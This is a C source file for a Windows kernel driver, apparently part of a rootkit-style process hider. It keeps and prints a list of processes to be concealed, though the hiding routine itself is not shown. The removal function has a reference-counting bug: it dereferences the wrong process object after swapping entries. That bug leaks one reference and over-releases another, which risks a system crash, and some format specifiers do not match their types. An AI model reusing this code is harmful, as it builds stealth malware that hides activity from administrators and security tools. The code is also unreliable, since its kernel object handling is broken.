#include "ProcessHider.h"



PEPROCESS HiddenProcesses[MAX_HIDDEN_PROCESSES];
int HiddenProcessCount = 0;


NTSTATUS Process_AddHiddenProcesses(PEPROCESS Process) {
	if (HiddenProcessCount >= MAX_HIDDEN_PROCESSES) {
		return STATUS_BUFFER_TOO_SMALL;
	}
    ObReferenceObject(Process);
	HiddenProcesses[HiddenProcessCount] = Process;
	HiddenProcessCount++;
	return STATUS_SUCCESS;

}
NTSTATUS Process_RemoveHiddenProcesses(ULONG ProcessId) {
    for (int i = 0; i < HiddenProcessCount; i++) {
        if ((ULONG)(ULONG_PTR)PsGetProcessId(HiddenProcesses[i]) == ProcessId) {
            HiddenProcesses[i] = HiddenProcesses[HiddenProcessCount - 1]; // Swap last element
            ObDereferenceObject(HiddenProcesses[i]);
            HiddenProcessCount--;
            return STATUS_SUCCESS;
        }
    }
    return STATUS_NOT_FOUND;
}
VOID Process_PrintHiddenProcesses()
{
    DbgPrint("=== Hidden Processes (%lu total) ===\n", HiddenProcessCount);

    for (int i = 0; i < HiddenProcessCount; i++)
    {
        if (HiddenProcesses[i])
        {
            ULONG pid = (ULONG)(ULONG_PTR)PsGetProcessId(HiddenProcesses[i]);
            PUCHAR imageName = (PUCHAR)((SHORTENEDACTEPROCESS*)HiddenProcesses[i])->ImageFileName; // Find this offset via WinDbg

            DbgPrint("[HIDDEN] PID: %u | Name: %.15s\n", pid, imageName);
        }
    }
}



